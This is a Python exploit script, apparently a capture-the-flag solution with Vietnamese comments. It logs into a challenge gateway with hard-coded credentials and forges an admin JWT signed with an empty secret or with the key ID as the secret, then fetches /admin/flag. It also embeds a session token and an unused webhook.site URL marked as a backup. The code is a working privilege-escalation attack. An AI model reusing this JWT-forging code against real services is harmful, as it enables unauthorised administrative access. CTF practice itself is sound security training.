import requests
import base64
import json
import hmac
import hashlib

# --- CẤU HÌNH ---
BASE_URL = "http://gateway.sanchoi.iahn.hanoi.vn:30038"
AUTH_TOKEN = "eyJleHAiOjE3NzU4NzU2NzQsInJvdXRlIjoidGVhbS0xMC05LXdoYXRhYm9yaW5ndGhpbmctMTc3NTg3Mzg2NSJ9.Pq3lcj79e6E2sxnXgZfrLckrDBCsz-v4esZghPISzok"
WEBHOOK_URL = "https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73" # Backup nếu cần

session = requests.Session()
session.cookies.set("FCTF_Auth_Token", AUTH_TOKEN)

def login():
    print("[*] Đang thực hiện đăng nhập...")
    login_url = f"{BASE_URL}/login"
    payload = {
        "username": "member01",
        "password": "hello2026"
    }
    try:
        # Thử đăng nhập bằng JSON (theo test_login.py đã thành công)
        response = session.post(login_url, json=payload)
        if response.status_code == 200:
            data = response.json()
            token = data.get("token")
            print(f"[+] Đăng nhập thành công!")
            print(f"[+] JWT Token: {token}")
            return token
        else:
            print(f"[-] Đăng nhập thất bại: {response.status_code}")
            print(f"[-] Phản hồi: {response.text}")
            return None
    except Exception as e:
        print(f"[!] Lỗi khi đăng nhập: {e}")
        return None

def base64_encode(data):
    return base64.urlsafe_b64encode(data).decode('utf-8').replace('=', '')

def forge_jwt(original_token, secret_key):
    print(f"[*] Đang thực hiện forge JWT với Secret Key: '{secret_key}'...")
    header = {"kid": "key-prod-v1", "alg": "HS256", "typ": "JWT"}
    
    # Payload đổi role thành admin
    payload = {
        "sub": "member01",
        "role": "admin",
        "iat": 1775873936,
        "exp": 1807409936
    }
    
    header_b64 = base64_encode(json.dumps(header).encode())
    payload_b64 = base64_encode(json.dumps(payload).encode())
    
    signing_input = f"{header_b64}.{payload_b64}".encode()
    
    # Ký bằng HS256 sử dụng Secret (thử chuỗi rỗng hoặc key-prod-v1)
    signature = hmac.new(secret_key.encode(), signing_input, hashlib.sha256).digest()
    signature_b64 = base64_encode(signature)
    
    return f"{header_b64}.{payload_b64}.{signature_b64}"

def get_flag(jwt_token):
    print("[*] Đang thử lấy Flag tại /admin/flag...")
    url = f"{BASE_URL}/admin/flag"
    headers = {
        "Authorization": f"Bearer {jwt_token}"
    }
    try:
        response = session.get(url, headers=headers)
        if response.status_code == 200:
            print(f"[!!!!] FLAG: {response.text}")
            return True
        else:
            print(f"[-] Thất bại: {response.status_code}")
            print(f"[-] Phản hồi: {response.text[:200]}")
            return False
    except Exception as e:
        print(f"[!] Lỗi khi lấy flag: {e}")
        return False

if __name__ == "__main__":
    token = login()
    if token:
        # Thử phương án 1: Secret rỗng (Empty Secret)
        print("\n[Trial 1] Thử với Secret Key là chuỗi rỗng...")
        forged_token_empty = forge_jwt(token, "")
        if get_flag(forged_token_empty):
            exit()

        # Thử phương án 2: Secret là chính giá trị kid
        print("\n[Trial 2] Thử với Secret Key là 'key-prod-v1'...")
        forged_token_kid = forge_jwt(token, "key-prod-v1")
        if get_flag(forged_token_kid):
            exit()
        
        print("\n[*] Chưa thành công. Hãy tìm Public Key hoặc gợi ý khác trên trang web.")
